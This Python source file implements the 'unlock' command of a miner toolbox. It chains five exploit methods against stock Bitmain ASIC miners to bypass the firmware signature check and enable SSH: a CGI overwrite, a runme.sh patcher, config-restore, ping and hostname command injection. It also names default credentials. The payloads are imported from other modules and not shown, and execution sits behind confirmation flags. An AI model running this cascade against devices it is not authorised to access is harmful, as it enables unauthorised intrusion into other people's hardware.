# SPDX-FileCopyrightText: 2026 D-Central Technologies <dev@d-central.tech>
# SPDX-License-Identifier: GPL-3.0-only

"""unlock command - automated signature bypass + SSH enable.

Five-method cascade with automatic fallback:
  1. Pre-July 2019: Direct CGI overwrite (fastest, works on old firmware)
  2. July 2019+: runme.sh patcher (still evidence-gap until Unlocker2 closes)
  3. Config restore injection: upload_conf.cgi with restoreConfig.sh
     (source-backed candidate, but still needs locked-stock validation)
  4. Ping injection: network_diag.cgi command injection (strong stock-Zynq
     route; stock S21/Amlogic still needs proof, no reboot triggered)
  5. Hostname injection: CVE-2018-11220 (legacy fallback, may cause reboot)

Reports the proof ladder explicitly: dry_run_ready, confirmation_required,
ssh_pre_existing (port 22 was already open), ssh_enabled_via_unlock (one
of the five methods + post-attempt port 22 open), failed (all five methods
failed), target_unreachable (port 80 not reachable). `proof_scope` is
distinct: ssh_already_open, ssh_opened_via_unlock, unlock_failed_all_methods,
target_unreachable, not_target_contacted.

SEC-1: the post-unlock SSH password hint is REDACTED from JSON / CSV /
table output by default. Use `--password-out FILE` to capture it to a
0600 owner-only file, or `--show-secrets` to inline it.
"""

from __future__ import annotations

import argparse
import asyncio
import csv
import io
import json

from rich.console import Console

from dcent_toolbox.cli.common import get_targets
from dcent_toolbox.cli.error_handler import next_step_hint
from dcent_toolbox.cli.commands._secret_output import (
    add_secret_output_args,
    redact_secret,
    show_secrets_enabled,
    write_password_file,
)
from dcent_toolbox.core.batch import run_batch, BatchResult
from dcent_toolbox.exploits.signature_bypass import (
    build_signature_bypass,
    build_july2019_bypass,
)
from dcent_toolbox.exploits.ssh_enabler import build_ssh_enabler
from dcent_toolbox.exploits.hostname_injection import enable_ssh_via_hostname
from dcent_toolbox.exploits.network_diag_injection import enable_ssh_via_ping
from dcent_toolbox.exploits.config_restore_injection import enable_ssh_via_config_restore
from dcent_toolbox.transport.web_upload import web_upload_bytes
from dcent_toolbox.transport.http import http_get
from dcent_toolbox.utils.network import check_port
from dcent_toolbox.utils.logging import log


AUTO_METHODS = [
    ("pre-july", "CGI overwrite signature bypass"),
    ("july2019", "runme.sh patcher signature bypass"),
    ("config-restore", "Config restore injection"),
    ("ping", "Network diagnostics ping injection"),
    ("hostname", "Hostname command injection"),
]


UNLOCK_STATE_DRY_RUN_READY = "dry_run_ready"
UNLOCK_STATE_CONFIRMATION_REQUIRED = "confirmation_required"
UNLOCK_STATE_SSH_PRE_EXISTING = "ssh_pre_existing"
UNLOCK_STATE_SSH_ENABLED_VIA_UNLOCK = "ssh_enabled_via_unlock"
UNLOCK_STATE_FAILED = "failed"
UNLOCK_STATE_TARGET_UNREACHABLE = "target_unreachable"

CONFIRMATION_STATE_NOT_REQUIRED_DRY_RUN = "not_required_dry_run"
CONFIRMATION_STATE_REQUIRED = "required"
CONFIRMATION_STATE_ACKNOWLEDGED_YES = "acknowledged_yes"

PROOF_SCOPE_NOT_TARGET_CONTACTED = "not_target_contacted"
PROOF_SCOPE_SSH_ALREADY_OPEN = "ssh_already_open"
PROOF_SCOPE_SSH_OPENED_VIA_UNLOCK = "ssh_opened_via_unlock"
PROOF_SCOPE_UNLOCK_FAILED_ALL_METHODS = "unlock_failed_all_methods"
PROOF_SCOPE_TARGET_UNREACHABLE = "target_unreachable"

UNLOCK_UNPROVEN_BEFORE_EXECUTION = (
    "actual SSH access, payload upload acceptance, post-unlock miner health, "
    "rollback, mining proof"
)
UNLOCK_UNPROVEN_AFTER_SUCCESS = (
    "post-unlock miner health, rollback, mining proof, persistence across reboot"
)

_FIELDNAMES = (
    "ip",
    "success",
    "unlock_state",
    "method_used",
    "proof_ladder_state",
    "proof_scope",
    "confirmation_state",
    "ssh_user_hint",
    "ssh_password_hint",
    "detail",
)


def register(subparsers: argparse._SubParsersAction) -> None:
    p = subparsers.add_parser(
        "unlock",
        help="Full unlock: signature bypass + SSH enable",
        description=(
            "Run a 5-method bypass cascade against stock Bitmain miners and "
            "report the proof ladder explicitly: dry_run_ready, "
            "confirmation_required, ssh_pre_existing, ssh_enabled_via_unlock, "
            "failed, target_unreachable. SSH being open after unlock IS proof "
            "of unlock; payload upload acceptance alone is not."
        ),
    )
    p.add_argument("targets", nargs="*", help="Target IPs, CIDR ranges, or CSV files")
    p.add_argument(
        "--from-facts",
        metavar="PATH",
        default=None,
        help=(
            "Local JSON facts for the plan-only Prepare/Unlock stage. "
            "No device contact. Uses the fail-closed capability profile."
        ),
    )
    p.add_argument(
        "--method", choices=["auto", "pre-july", "july2019", "config-restore", "ping", "hostname"],
        default="auto",
        help="Bypass method (default: auto plan-only; choose an explicit method with --yes to execute)",
    )
    p.add_argument(
        "--dry-run", "--plan", action="store_true",
        help="Show the unlock plan only; do not contact targets or upload payloads",
    )
    p.add_argument(
        "-y", "--yes", action="store_true", default=argparse.SUPPRESS,
        help="Acknowledge and execute one explicit unlock method",
    )
    add_secret_output_args(p)
    p.set_defaults(func=run)


def _unlock_row(
    *,
    ip: str,
    success: bool,
    unlock_state: str,
    proof_scope: str,
    confirmation_state: str,
    detail: str,
    method_used: str = "",
    ssh_user_hint: str = "",
    ssh_password_hint: str = "",
) -> dict[str, object]:
    return {
        "ip": ip,
        "success": success,
        "unlock_state": unlock_state,
        "method_used": method_used,
        "proof_ladder_state": unlock_state,
        "proof_scope": proof_scope,
        "confirmation_state": confirmation_state,
        "ssh_user_hint": ssh_user_hint,
        "ssh_password_hint": ssh_password_hint,
        "detail": detail,
    }


def _print_unlock_rows(console: Console, rows: list[dict[str, object]], *, fmt: str) -> None:
    if fmt == "json":
        print(json.dumps({"results": rows}, indent=2))
        return
    if fmt == "csv":
        output = io.StringIO()
        writer = csv.DictWriter(output, fieldnames=_FIELDNAMES)
        writer.writeheader()
        writer.writerows(rows)
        print(output.getvalue().rstrip())
        return
    # Use plain `print()` for the detail text so long detail strings are not
    # broken by Rich's soft word-wrap. Color cues are still emitted via a
    # short prefix line. This keeps detail substrings (e.g. "No network
    # checks") matchable by automation/tests reading captured stdout.
    for row in rows:
        state = row.get("unlock_state")
        if state in (UNLOCK_STATE_SSH_ENABLED_VIA_UNLOCK, UNLOCK_STATE_SSH_PRE_EXISTING):
            print(f"  {row.get('ip', '')}: {row.get('detail', '')}")
            if row.get("ssh_user_hint") and row.get("ssh_password_hint"):
                print(
                    f"    Connect: ssh {row['ssh_user_hint']}@{row.get('ip', '')} "
                    f"(password: {row['ssh_password_hint']})"
                )
        elif state in (UNLOCK_STATE_DRY_RUN_READY, UNLOCK_STATE_CONFIRMATION_REQUIRED):
            print(f"  {row.get('ip', '')}: {state} - {row.get('detail', '')}")
        else:
            print(f"  {row.get('ip', '')}: {row.get('detail', '')}")


def _empty_envelope(fmt: str) -> None:
    if fmt == "json":
        print(json.dumps({"results": []}, indent=2))
        return
    if fmt == "csv":
        output = io.StringIO()
        writer = csv.DictWriter(output, fieldnames=_FIELDNAMES)
        writer.writeheader()
        print(output.getvalue().rstrip())


def _plan_rows(miners, *, method: str) -> list[dict[str, object]]:
    if method == "auto":
        method_summary = ", ".join(m for m, _ in AUTO_METHODS)
        detail = (
            f"Auto plan only — methods that would be considered in order: "
            f"{method_summary}. No network checks, uploads, or SSH changes have been attempted. "
            f"Choose an explicit --method and rerun with --yes to execute. "
            f"Proof pending after execute: {UNLOCK_UNPROVEN_BEFORE_EXECUTION}."
        )
    else:
        label = dict(AUTO_METHODS).get(method, method)
        detail = (
            f"Method plan only — {method} ({label}). "
            f"No network checks, uploads, or SSH changes have been attempted. "
            f"Rerun with --yes to execute. "
            f"Proof pending after execute: {UNLOCK_UNPROVEN_BEFORE_EXECUTION}."
        )
    return [
        _unlock_row(
            ip=miner.ip,
            success=True,
            unlock_state=UNLOCK_STATE_DRY_RUN_READY,
            proof_scope=PROOF_SCOPE_NOT_TARGET_CONTACTED,
            confirmation_state=CONFIRMATION_STATE_NOT_REQUIRED_DRY_RUN,
            method_used="" if method == "auto" else method,
            detail=detail,
        )
        for miner in miners
    ]


# ---------------------------------------------------------------------------
# Reusable web-bypass SSH-enable entry point (P2-B, 2026-06-02)
# ---------------------------------------------------------------------------
#
# `dcent install --auto-unlock` needs to run the SAME 5-method Zynq web-CGI
# bypass cascade that `dcent unlock` runs, WITHOUT reimplementing it. This
# module-level coroutine is that single shared entry point: `unlock_op`
# (inside `run`) and the install orchestrator both call it. It performs the
# exact cascade — port-80 reachability → already-open short-circuit →
# pre-july CGI overwrite → july2019 patcher → config-restore → ping →
# hostname — and verifies SSH by polling port 22 AFTER each attempt (no
# fabricated success: a method only "wins" when port 22 actually opens).
#
# Returns a structured dict carrying the proof-ladder vocabulary so callers
# can render it uniformly:
#   {"success": bool, "unlock_state": <UNLOCK_STATE_*>,
#    "proof_scope": <PROOF_SCOPE_*>, "method_used": str, "detail": str}
#
# LIVE-EXECUTION BOUNDARY: this contacts the target (web upload + port
# probes). Callers MUST gate it behind --yes; it is never auto-fired.


async def enable_ssh_via_web_bypass(
    ip: str,
    password: str = "root",
    method: str = "auto",
    *,
    _check_port=None,
    _pre_july=None,
    _july2019=None,
    _enable_ssh=None,
    _config_restore=None,
    _ping=None,
    _hostname=None,
) -> dict[str, object]:
    """Run the Zynq web-CGI bypass cascade and verify SSH actually opened.

    This is the single shared SSH-enable entry point reused by
    ``dcent unlock`` and ``dcent install --auto-unlock``. The leading
    underscore keyword args are injection seams so tests exercise the full
    orchestration with NO network/hardware contact (mock paramiko/httpx/
    sockets). When unset they bind to the real cascade functions.

    Honesty contract: SSH being open AFTER an attempt IS the proof of
    unlock. A bare payload-upload acceptance is NOT — every branch
    re-probes port 22 and only reports ``ssh_enabled_via_unlock`` when the
    port is confirmed open.
    """
    check = _check_port or check_port
    pre_july = _pre_july or _try_pre_july_bypass
    july2019 = _july2019 or _try_july2019_bypass
    enable_ssh = _enable_ssh or _enable_ssh_and_verify
    config_restore = _config_restore or enable_ssh_via_config_restore
    ping = _ping or enable_ssh_via_ping
    hostname = _hostname or enable_ssh_via_hostname

    # Port 80 must be reachable for the web-CGI rail.
    if not await check(ip, 80):
        return {
            "success": False,
            "unlock_state": UNLOCK_STATE_TARGET_UNREACHABLE,
            "proof_scope": PROOF_SCOPE_TARGET_UNREACHABLE,
            "method_used": "",
            "detail": "HTTP port 80 not reachable — the web-bypass rail is unavailable.",
        }

    # SSH already open → no payload uploaded.
    if await check(ip, 22):
        return {
            "success": True,
            "unlock_state": UNLOCK_STATE_SSH_PRE_EXISTING,
            "proof_scope": PROOF_SCOPE_SSH_ALREADY_OPEN,
            "method_used": "pre_existing",
            "detail": "Port 22 was already open; no exploit payload was uploaded.",
        }

    def _won(method_used: str, label: str) -> dict[str, object]:
        return {
            "success": True,
            "unlock_state": UNLOCK_STATE_SSH_ENABLED_VIA_UNLOCK,
            "proof_scope": PROOF_SCOPE_SSH_OPENED_VIA_UNLOCK,
            "method_used": method_used,
            "detail": (
                f"SSH port 22 verified open after unlock ({label}). "
                f"Proof pending: {UNLOCK_UNPROVEN_AFTER_SUCCESS}."
            ),
        }

    # --- Method 1: Pre-July 2019 CGI overwrite ---
    if method in ("auto", "pre-july"):
        if await pre_july(ip, password):
            if await enable_ssh(ip, password):
                return _won("pre-july", "pre-July CGI overwrite")

    # --- Method 2: July 2019+ runme.sh patcher ---
    if method in ("auto", "july2019"):
        if await july2019(ip, password):
            if await enable_ssh(ip, password):
                return _won("july2019", "July 2019 runme.sh patcher")

    # --- Method 3: Config restore injection (upload_conf.cgi) ---
    if method in ("auto", "config-restore"):
        success, _msg = await config_restore(ip, username="root", password=password)
        if success:
            await asyncio.sleep(5)
            for _ in range(5):
                if await check(ip, 22):
                    return _won("config-restore", "config-restore injection")
                await asyncio.sleep(3)

    # --- Method 4: Ping injection (network_diag.cgi) ---
    if method in ("auto", "ping"):
        success, _msg = await ping(ip, username="root", password=password)
        if success:
            await asyncio.sleep(5)
            for _ in range(5):
                if await check(ip, 22):
                    return _won("ping", "network_diag.cgi ping injection")
                await asyncio.sleep(3)

    # --- Method 5: Hostname injection fallback ---
    if method in ("auto", "hostname"):
        success, _msg = await hostname(ip, password=password)
        if success:
            await asyncio.sleep(5)
            for _ in range(5):
                if await check(ip, 22):
                    return _won("hostname", "hostname command injection")
                await asyncio.sleep(3)

    return {
        "success": False,
        "unlock_state": UNLOCK_STATE_FAILED,
        "proof_scope": PROOF_SCOPE_UNLOCK_FAILED_ALL_METHODS,
        "method_used": "",
        "detail": (
            "All web-bypass methods failed (CGI overwrite, runme.sh patcher, "
            "config-restore, ping injection, hostname injection). The web-admin "
            "password may not be 'root', the CGI endpoints may be removed, or "
            "the firmware is post-lock. Fall back to the SD-card boot route."
        ),
    }


def run(args: argparse.Namespace) -> None:
    console = Console()
    facts = (getattr(args, "from_facts", None) or "").strip()
    if facts:
        from dcent_toolbox.core.device_capabilities import load_observations_from_path
        from dcent_toolbox.core.prepare_access import plan_access_preparation

        fmt = getattr(args, "output_format", "table")
        try:
            obs = load_observations_from_path(facts)
        except (OSError, ValueError, json.JSONDecodeError) as exc:
            if fmt == "json":
                print(json.dumps({"error": "invalid_facts", "message": str(exc)}, indent=2))
            else:
                console.print(f"[red]Could not read --from-facts: {exc}[/red]")
            return
        prepare = plan_access_preparation(obs)
        from dcent_toolbox.core.unlock_rehearsal import plan_unlock_rehearsal

        rehearsal = plan_unlock_rehearsal(obs, prepare=prepare)
        payload = prepare.to_dict()
        payload["rehearsal"] = rehearsal.to_dict()
        if fmt == "json":
            print(json.dumps({"results": [payload], "prepare": payload, "rehearsal": rehearsal.to_dict()}, indent=2))
        else:
            console.print(f"Prepare: {prepare.state} · {prepare.strategy}")
            console.print(prepare.reason)
            if rehearsal.sha256:
                console.print(
                    f"Rehearsal: {rehearsal.filename} sha256={rehearsal.sha256} "
                    f"({rehearsal.bytes} bytes). Not uploaded."
                )
            else:
                console.print(f"Rehearsal: {rehearsal.status} · {rehearsal.reason}")
            if prepare.command:
                console.print(f"Next: {prepare.command}")
        return

    miners = get_targets(args)
    fmt = getattr(args, "output_format", "table")
    structured = fmt in ("json", "csv")
    show_secrets = show_secrets_enabled(args)
    password_out = getattr(args, "password_out", None)

    if not miners:
        if structured:
            _empty_envelope(fmt)
            return
        console.print("[red]No targets specified[/red]")
        return

    password = getattr(args, "password", None) or "root"
    concurrency = getattr(args, "concurrency", 5)
    method = getattr(args, "method", "auto")
    dry_run = bool(getattr(args, "dry_run", False))

    # Plan-only paths: dry_run OR auto-method (auto is plan-only by design).
    if dry_run or method == "auto":
        rows = _plan_rows(miners, method=method)
        _print_unlock_rows(console, rows, fmt=fmt)
        if not structured:
            if method == "auto":
                console.print(
                    "[yellow]Auto unlock is plan-only. Choose one explicit --method and rerun with --yes after fingerprinting the target.[/yellow]"
                )
            else:
                console.print("[green]Plan complete. No unlock was attempted.[/green]")
        return

    if not getattr(args, "yes", False):
        rows = [
            _unlock_row(
                ip=miner.ip,
                success=False,
                unlock_state=UNLOCK_STATE_CONFIRMATION_REQUIRED,
                proof_scope=PROOF_SCOPE_NOT_TARGET_CONTACTED,
                confirmation_state=CONFIRMATION_STATE_REQUIRED,
                method_used=method,
                detail=(
                    "Unlock execution requires --yes after reviewing the plan. "
                    f"Method {method} would upload an exploit payload to the target. "
                    "No network checks, uploads, or SSH changes have been attempted. "
                    f"Proof pending before execution: {UNLOCK_UNPROVEN_BEFORE_EXECUTION}."
                ),
            )
            for miner in miners
        ]
        _print_unlock_rows(console, rows, fmt=fmt)
        return

    async def unlock_op(miner):
        # Delegate to the single shared web-bypass cascade so `dcent unlock`
        # and `dcent install --auto-unlock` can never drift apart.
        outcome = await enable_ssh_via_web_bypass(miner.ip, password, method)
        unlock_state = str(outcome.get("unlock_state", ""))
        success = bool(outcome.get("success"))
        if unlock_state == UNLOCK_STATE_FAILED:
            error = (
                "All 5 bypass methods failed.\n"
                "    Methods tried: CGI overwrite, runme.sh patcher, config restore injection,\n"
                "                   ping injection, hostname injection.\n"
                "    This may happen if: web auth password is not 'root', or CGI endpoints are removed.\n"
                "    \n"
                "    Alternative: Use SD card boot method:\n"
                "      dcent sdcard build -f <dcentos-package> -o sdcard.img\n"
                "      Write to microSD, insert in S9, set JP4 jumper to LEFT, power on."
            )
        elif unlock_state == UNLOCK_STATE_TARGET_UNREACHABLE:
            error = "HTTP port 80 not reachable"
        else:
            error = ""
        return BatchResult(
            miner=miner,
            success=success,
            message=str(outcome.get("detail", "")) if success else "",
            error=error,
            data={
                "unlock_state": unlock_state,
                "proof_scope": outcome.get("proof_scope", ""),
                "method_used": outcome.get("method_used", ""),
            },
        )

    results = asyncio.run(run_batch(
        miners, unlock_op, concurrency=concurrency, label="Unlocking miners",
        show_progress=(fmt == "table"),
    ))

    rows: list[dict[str, object]] = []
    secrets_for_file: list[str] = []
    for r in results:
        data = r.data if isinstance(r.data, dict) else {}
        unlock_state = data.get("unlock_state") or (
            UNLOCK_STATE_SSH_ENABLED_VIA_UNLOCK if r.success else UNLOCK_STATE_FAILED
        )
        proof_scope = data.get("proof_scope") or (
            PROOF_SCOPE_SSH_OPENED_VIA_UNLOCK if r.success else PROOF_SCOPE_UNLOCK_FAILED_ALL_METHODS
        )
        method_used = data.get("method_used", "")
        if unlock_state == UNLOCK_STATE_SSH_PRE_EXISTING:
            detail = (
                f"{r.message or 'SSH already enabled'}. "
                "Port 22 was open before any unlock method was attempted; "
                "no exploit payload was uploaded."
            )
            ssh_user_hint = ""  # unknown — preexisting SSH may have any creds
            ssh_password_hint = ""
        elif unlock_state == UNLOCK_STATE_SSH_ENABLED_VIA_UNLOCK:
            detail = (
                f"{r.message or 'Unlock successful'}. "
                f"SSH port 22 verified open after unlock. "
                f"Proof pending: {UNLOCK_UNPROVEN_AFTER_SUCCESS}."
            )
            ssh_user_hint = "root"
            ssh_password_hint = "admin"
        else:
            detail = r.error or r.message or "Unlock failed"
            ssh_user_hint = ""
            ssh_password_hint = ""
        # SEC-1: capture the unredacted hint to --password-out before
        # redacting it from the rendered row.
        if password_out and ssh_user_hint and ssh_password_hint:
            secrets_for_file.append(
                f"{r.miner.ip}\tssh\t{ssh_user_hint}:{ssh_password_hint}"
            )
        rows.append(_unlock_row(
            ip=r.miner.ip,
            success=r.success,
            unlock_state=unlock_state,
            proof_scope=proof_scope,
            confirmation_state=CONFIRMATION_STATE_ACKNOWLEDGED_YES,
            method_used=method_used,
            ssh_user_hint=ssh_user_hint,
            # SEC-1: the SSH password hint is a credential — redact it from
            # JSON/CSV/table output unless --show-secrets.
            ssh_password_hint=redact_secret(ssh_password_hint, show=show_secrets),
            detail=detail,
        ))

    if password_out and secrets_for_file:
        payload = "\n".join(secrets_for_file) + "\n"
        written = write_password_file(password_out, payload)
        if not structured:
            console.print(
                f"[green]Wrote {len(secrets_for_file)} credential hint(s) to "
                f"{written} (mode 0600).[/green]"
            )

    _print_unlock_rows(console, rows, fmt=fmt)

    if fmt == "table":
        success_count = sum(1 for r in results if r.success)
        console.print(f"\n[bold]{success_count}/{len(results)} unlocked[/bold]")
        if results and success_count == 0:
            hint = next_step_hint("unlock", error_kind="all_methods_failed")
            if hint:
                console.print(f"[dim]hint:[/dim] {hint}")


async def _try_pre_july_bypass(ip: str, password: str) -> bool:
    """Try pre-July 2019 CGI overwrite method.

    Uploads tar.gz with cgi-bin/upgrade.cgi directly. On pre-July firmware,
    the stock CGI extracts the tar and our replacement overwrites it.
    Expected response: "Incorrect firmware" (normal, no ubi_info in this tar).
    """
    bypass_data = build_signature_bypass()
    success, msg = await web_upload_bytes(
        ip, bypass_data, "signature.tar.gz",
        password=password, timeout=30.0,
    )
    if not success:
        # "Cannot Find Signature" = RSA-checked firmware; any other error = auth/network/etc.
        # Either way the upload didn't land, so this method won't work.
        return False

    # Upload accepted — wait for CGI replacement to take effect
    await asyncio.sleep(3)
    return True


async def _try_july2019_bypass(ip: str, password: str) -> bool:
    """Try July 2019+ runme.sh patcher method."""
    patcher_data = build_july2019_bypass()
    success, msg = await web_upload_bytes(
        ip, patcher_data, "dcent-sig-patcher.tar.gz",
        password=password, timeout=30.0,
    )
    if not success:
        return False

    # Wait for runme.sh to execute and replace the CGI
    await asyncio.sleep(3)

    # Verify via dcent_check.cgi
    resp = await http_get(
        f"http://{ip}/cgi-bin/dcent_check.cgi",
        username="root", password=password,
        timeout=5.0, digest_auth=True,
    )
    if resp and resp.status_code == 200 and "ok" in resp.text:
        log.info(f"{ip}: July 2019 bypass verified via dcent_check.cgi")
        return True

    # Without dcent_check.cgi verification, we cannot confirm the bypass.
    return False


async def _enable_ssh_and_verify(ip: str, password: str) -> bool:
    """Upload SSH enabler and verify SSH comes up."""
    ssh_data = build_ssh_enabler()
    success, msg = await web_upload_bytes(
        ip, ssh_data, "dcentos-ssh-enabler.tar.gz",
        password=password, timeout=30.0,
    )
    if not success:
        return False

    # Wait for SSH to start
    await asyncio.sleep(5)
    for _ in range(5):
        if await check_port(ip, 22):
            return True
        await asyncio.sleep(3)

    return False
